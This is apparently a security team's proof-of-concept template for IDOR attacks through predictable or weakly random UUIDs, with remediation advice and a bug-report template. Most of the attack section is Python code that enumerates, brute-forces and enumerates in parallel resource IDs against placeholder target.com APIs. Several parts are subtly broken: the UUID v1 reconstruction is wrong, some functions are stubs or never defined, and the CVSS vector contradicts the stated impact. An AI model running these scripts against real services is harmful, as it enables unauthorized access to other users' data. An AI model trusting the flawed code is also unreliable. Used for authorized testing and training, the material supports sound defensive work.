# UUID/GUID Brute Force IDOR PoC Template

## Vulnerability Overview

**Vulnerability Type:** IDOR via Predictable UUID/GUID  
**Severity:** High  
**CVSS 3.1 Score:** 7.5 (High)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H  
**CWE:** CWE-338 (Use of Cryptographically Weak Pseudo-Random Number Generator)  

## Description

While UUIDs/GUIDs are designed to be unpredictable, weak implementations or predictable patterns can make them vulnerable to brute force or prediction attacks. This includes UUIDs with insufficient entropy, time-based UUIDs that leak information, or poorly seeded random number generators.

## UUID/GUID Types and Weaknesses

### UUID Version 1 (Time-based + MAC Address)
```
Format: xxxxxxxx-xxxx-1xxx-xxxx-xxxxxxxxxxxx
Example: 550e8400-e29b-11d4-a716-446655440000

Weaknesses:
- Contains timestamp (first 60 bits)
- Contains MAC address (last 48 bits)
- Predictable sequence
```

**Exploitation:**
```python
import uuid
from datetime import datetime, timedelta

# Generate UUID v1
u1 = uuid.uuid1()
print(f"UUID v1: {u1}")
print(f"Time component: {u1.time}")
print(f"Node (MAC): {hex(u1.node)}")

# Predict adjacent UUIDs
def predict_uuid_v1_range(known_uuid, time_range_seconds=3600):
    """Generate likely UUID v1 values near a known UUID"""
    candidates = []
    
    # Extract components
    time_component = known_uuid.time
    node = known_uuid.node
    clock_seq = known_uuid.clock_seq
    
    # Generate UUIDs in time range
    for offset in range(-time_range_seconds * 10000000, time_range_seconds * 10000000, 100000):
        new_time = time_component + offset
        # Reconstruct UUID (simplified - actual implementation more complex)
        # Test sequential clock sequences
        for seq_offset in range(-100, 100):
            new_clock_seq = (clock_seq + seq_offset) % 16384
            # Generate candidate UUID
            candidate = f"{new_time:016x}-{new_clock_seq:04x}-{node:012x}"
            candidates.append(candidate)
    
    return candidates

# Test candidates
known_uuid = uuid.UUID('550e8400-e29b-11d4-a716-446655440000')
candidates = predict_uuid_v1_range(known_uuid)
print(f"Generated {len(candidates)} candidate UUIDs")
```

### UUID Version 4 (Random)
```
Format: xxxxxxxx-xxxx-4xxx-xxxx-xxxxxxxxxxxx
Example: 3d813cbb-47fb-4d3b-a5d2-11f47f55e4e1

Weaknesses:
- Depends on RNG quality
- Weak seeding can make it predictable
- Some implementations use time-based seeds
```

**Testing for Weak RNG:**
```python
import requests
import uuid

def test_uuid_randomness(endpoint, iterations=1000):
    """Collect UUIDs and test for patterns"""
    uuids = []
    
    for i in range(iterations):
        response = requests.post(endpoint)
        resource_uuid = response.json()['id']
        uuids.append(uuid.UUID(resource_uuid))
    
    # Analyze for patterns
    print(f"Collected {len(uuids)} UUIDs")
    
    # Check for sequential patterns
    int_uuids = [u.int for u in uuids]
    diffs = [int_uuids[i+1] - int_uuids[i] for i in range(len(int_uuids)-1)]
    
    avg_diff = sum(diffs) / len(diffs)
    print(f"Average difference: {avg_diff}")
    
    # Low average diff indicates weak randomness
    if avg_diff < 1000000:
        print("[!] WEAK RANDOMNESS DETECTED")
        return True
    
    return False

# Test endpoint
test_uuid_randomness('https://target.com/api/create_resource')
```

### Flawed UUID Generation

**Example: Time-seeded UUID**
```javascript
// VULNERABLE: Time-based seeding
function generateUUID() {
  var timestamp = Date.now();
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
    var r = (timestamp + Math.random() * 16) % 16 | 0;
    timestamp = Math.floor(timestamp / 16);
    return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
  });
}
```

**Attack:** Generate UUIDs for known timestamps
```python
from datetime import datetime, timedelta
import math

def generate_predictable_uuid(timestamp_ms):
    """Replicate flawed UUID generation"""
    # Implement the vulnerable logic from above
    # Generate UUIDs for specific timestamps
    pass

# Enumerate UUIDs for specific time window
start_time = datetime(2024, 1, 1, 12, 0, 0)
for seconds in range(3600):  # 1 hour window
    ts = int((start_time + timedelta(seconds=seconds)).timestamp() * 1000)
    predicted_uuid = generate_predictable_uuid(ts)
    # Test if this UUID exists
    test_uuid_access(predicted_uuid)
```

## Proof of Concept: UUID Enumeration

### 1. Time-Based UUID Prediction

```python
import requests
import uuid
from datetime import datetime, timedelta

def enumerate_uuid_v1(base_url, known_uuid_str):
    """Enumerate UUID v1 resources"""
    known = uuid.UUID(known_uuid_str)
    
    # Extract time component
    base_time = known.time
    node = known.node
    
    print(f"[*] Base UUID: {known}")
    print(f"[*] Timestamp: {base_time}")
    print(f"[*] Node (MAC): {hex(node)}")
    
    found = []
    
    # Enumerate adjacent times (±1 hour)
    time_range = 3600 * 10000000  # 1 hour in 100ns intervals
    
    for time_offset in range(-time_range, time_range, 100000):
        new_time = base_time + time_offset
        
        # Try different clock sequences
        for clock_seq in range(16384):
            # Construct candidate UUID
            fields = (
                (new_time & 0xFFFFFFFF00000000) >> 32,  # time_low
                (new_time & 0x0000FFFF0000) >> 16,       # time_mid
                (new_time & 0x0FFF) | 0x1000,             # time_hi_version
                clock_seq >> 8,                           # clock_seq_hi
                clock_seq & 0xFF,                         # clock_seq_low
                node                                      # node
            )
            
            candidate = uuid.UUID(fields=fields)
            
            # Test access
            url = f"{base_url}/{str(candidate)}"
            response = requests.get(url, timeout=2)
            
            if response.status_code == 200:
                print(f"[+] Found: {candidate}")
                found.append(candidate)
    
    return found

# Execute
found_resources = enumerate_uuid_v1(
    'https://target.com/api/document',
    '550e8400-e29b-11d4-a716-446655440000'
)
```

### 2. Pattern-Based Brute Force

```python
import requests
import itertools

def brute_force_uuid_pattern(base_url, pattern):
    """
    Brute force UUID with known pattern
    pattern: "550e8400-XXXX-11d4-a716-446655440000"
    X = unknown nibbles
    """
    
    # Parse pattern to identify unknown positions
    unknown_positions = [i for i, char in enumerate(pattern) if char == 'X']
    num_unknowns = len(unknown_positions)
    
    print(f"[*] Pattern: {pattern}")
    print(f"[*] Unknown positions: {num_unknowns}")
    print(f"[*] Total possibilities: 16^{num_unknowns} = {16**num_unknowns}")
    
    if num_unknowns > 8:
        print("[!] Too many unknowns for brute force")
        return []
    
    found = []
    
    # Generate all combinations
    for combo in itertools.product('0123456789abcdef', repeat=num_unknowns):
        candidate = list(pattern)
        for i, char in zip(unknown_positions, combo):
            candidate[i] = char
        
        candidate_uuid = ''.join(candidate)
        
        # Test access
        url = f"{base_url}/{candidate_uuid}"
        response = requests.get(url, timeout=1)
        
        if response.status_code == 200:
            print(f"[+] Found: {candidate_uuid}")
            found.append(candidate_uuid)
    
    return found

# Example: Only 4 nibbles unknown (16^4 = 65,536 possibilities)
found = brute_force_uuid_pattern(
    'https://target.com/api/resource',
    '550e8400-XXXX-11d4-a716-446655440000'
)
```

### 3. Distributed UUID Cracking

```python
import requests
import multiprocessing
from functools import partial

def check_uuid_batch(base_url, uuid_batch):
    """Check batch of UUIDs"""
    results = []
    
    for candidate_uuid in uuid_batch:
        url = f"{base_url}/{candidate_uuid}"
        try:
            response = requests.get(url, timeout=2)
            if response.status_code == 200:
                results.append({
                    'uuid': candidate_uuid,
                    'data': response.json()
                })
        except:
            pass
    
    return results

def parallel_uuid_enumeration(base_url, uuid_candidates, workers=10):
    """Enumerate UUIDs in parallel"""
    
    # Split candidates into batches
    batch_size = len(uuid_candidates) // workers
    batches = [uuid_candidates[i:i+batch_size] 
               for i in range(0, len(uuid_candidates), batch_size)]
    
    # Process in parallel
    with multiprocessing.Pool(workers) as pool:
        check_func = partial(check_uuid_batch, base_url)
        results = pool.map(check_func, batches)
    
    # Flatten results
    found = [item for batch in results for item in batch]
    
    return found

# Generate candidates (example: predictable UUID v4)
candidates = [str(uuid.uuid4()) for _ in range(100000)]

# Execute parallel enumeration
found = parallel_uuid_enumeration(
    'https://target.com/api/resource',
    candidates,
    workers=20
)

print(f"[+] Found {len(found)} accessible resources")
```

## Advanced Techniques

### 1. Birthday Attack on UUIDs

```python
import math

def calculate_collision_probability(space_size, attempts):
    """Calculate probability of collision (birthday paradox)"""
    exponent = -(attempts ** 2) / (2 * space_size)
    probability = 1 - math.exp(exponent)
    return probability

# UUID v4 has ~122 bits of randomness (2^122)
space_size = 2 ** 122

# How many UUIDs needed for 50% collision chance?
for attempts in [2**40, 2**50, 2**60, 2**61]:
    prob = calculate_collision_probability(space_size, attempts)
    print(f"After {attempts:,} attempts: {prob*100:.4f}% collision probability")

# Result: ~2^61 UUIDs needed for 50% collision
# If app generated 1M UUIDs/sec, would take 73 million years
# Conclusion: Proper UUID v4 is safe from birthday attacks
```

### 2. Machine ID Extraction from UUID v1

```python
def extract_mac_from_uuid_v1(uuid_str):
    """Extract MAC address from UUID v1"""
    u = uuid.UUID(uuid_str)
    mac = u.node
    
    mac_str = ':'.join([f'{(mac >> (40 - 8*i)) & 0xFF:02x}' for i in range(6)])
    
    print(f"UUID: {uuid_str}")
    print(f"MAC Address: {mac_str}")
    
    return mac_str

# This can help narrow down which machine generated the UUID
extract_mac_from_uuid_v1('550e8400-e29b-11d4-a716-446655440000')
```

### 3. Statistical Analysis for Weak RNG Detection

```python
import numpy as np
from scipy import stats

def analyze_uuid_randomness(uuids):
    """Perform statistical tests on UUID randomness"""
    
    # Convert UUIDs to integers
    int_values = [uuid.UUID(u).int for u in uuids]
    
    # Test 1: Chi-square test for uniformity
    observed, _ = np.histogram(int_values, bins=100)
    chi_square, p_value = stats.chisquare(observed)
    
    print(f"Chi-square test: χ² = {chi_square}, p = {p_value}")
    if p_value < 0.05:
        print("[!] UUIDs may not be uniformly distributed")
    
    # Test 2: Autocorrelation (check for sequential patterns)
    diffs = np.diff(int_values)
    autocorr = np.correlate(diffs, diffs, mode='full')
    
    if max(abs(autocorr)) > len(diffs) * 0.1:
        print("[!] Significant autocorrelation detected")
    
    # Test 3: Entropy estimation
    bit_string = ''.join([bin(v)[2:].zfill(128) for v in int_values[:100]])
    entropy = calculate_entropy(bit_string)
    
    print(f"Estimated entropy: {entropy} bits/byte")
    if entropy < 7.5:
        print("[!] Low entropy detected")

def calculate_entropy(data):
    """Calculate Shannon entropy"""
    if not data:
        return 0
    
    entropy = 0
    for x in set(data):
        p_x = float(data.count(x)) / len(data)
        if p_x > 0:
            entropy += - p_x * math.log2(p_x)
    
    return entropy

# Collect and analyze
uuids = collect_uuids_from_api(1000)
analyze_uuid_randomness(uuids)
```

## Impact Assessment

**Confidentiality:** High - Unauthorized access to resources  
**Integrity:** Medium - Potential modification if write access available  
**Availability:** Low - Generally no DoS impact

**Severity Factors:**
- Weak UUID generation: High
- Predictable patterns: High
- UUID v1 usage: Medium
- Large search space: Low (but possible with time/resources)

## Remediation

### 1. Use Cryptographically Secure UUIDs

```python
# Python: Use UUID v4 with secure random
import uuid

# Good
resource_id = uuid.uuid4()  # Uses os.urandom()

# Even better: Use secrets module
import secrets

def generate_secure_id():
    return secrets.token_urlsafe(32)  # 256-bit random token
```

```javascript
// Node.js: Use crypto module
const crypto = require('crypto');

function generateSecureUUID() {
  return crypto.randomUUID();  // Uses crypto-strong RNG
}

// Or use dedicated library
const { v4: uuidv4 } = require('uuid');
const id = uuidv4();
```

### 2. Add Authorization Checks (Defense in Depth)

```python
@app.route('/api/resource/<uuid:resource_id>')
@login_required
def get_resource(resource_id):
    resource = Resource.query.get_or_404(resource_id)
    
    # Even with UUIDs, verify ownership
    if resource.owner_id != current_user.id:
        abort(403)
    
    return jsonify(resource.to_dict())
```

### 3. Avoid UUID v1

```python
# DON'T use UUID v1 (time + MAC based)
bad_id = uuid.uuid1()  # Predictable!

# DO use UUID v4 (random)
good_id = uuid.uuid4()  # Cryptographically random
```

### 4. Rate Limiting

```python
@limiter.limit("100 per hour")
@app.route('/api/resource/<uuid:resource_id>')
def get_resource(resource_id):
    # Slow down brute force attempts
    pass
```

## References

- **RFC 4122 (UUID Spec):** https://tools.ietf.org/html/rfc4122
- **CWE-338:** https://cwe.mitre.org/data/definitions/338.html
- **UUID Prediction Research:** https://duo.com/labs/research/sso-security

## Report Template

```markdown
**Title:** Predictable UUID Generation Enables IDOR

**Severity:** High (CVSS 7.5)

**Description:**
The application uses UUID version 1 for resource identifiers, which contains
predictable timestamp and MAC address components. This allows attackers to
enumerate and access unauthorized resources.

**Vulnerable UUID:**
550e8400-e29b-11d4-a716-446655440000

**Steps to Reproduce:**
1. Create resource and note UUID: 550e8400-e29b-11d4-a716-446655440000
2. Extract timestamp component from UUID
3. Generate candidate UUIDs for adjacent timestamps
4. Test candidates and access unauthorized resources

**Impact:**
- Unauthorized access to resources despite UUID usage
- Enumeration of resources within time windows
- MAC address disclosure

**Proof of Concept:**
[Python script demonstrating UUID v1 prediction and enumeration]

**Remediation:**
1. Replace UUID v1 with UUID v4 (crypto-random)
2. Add authorization checks regardless of ID type
3. Implement rate limiting
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
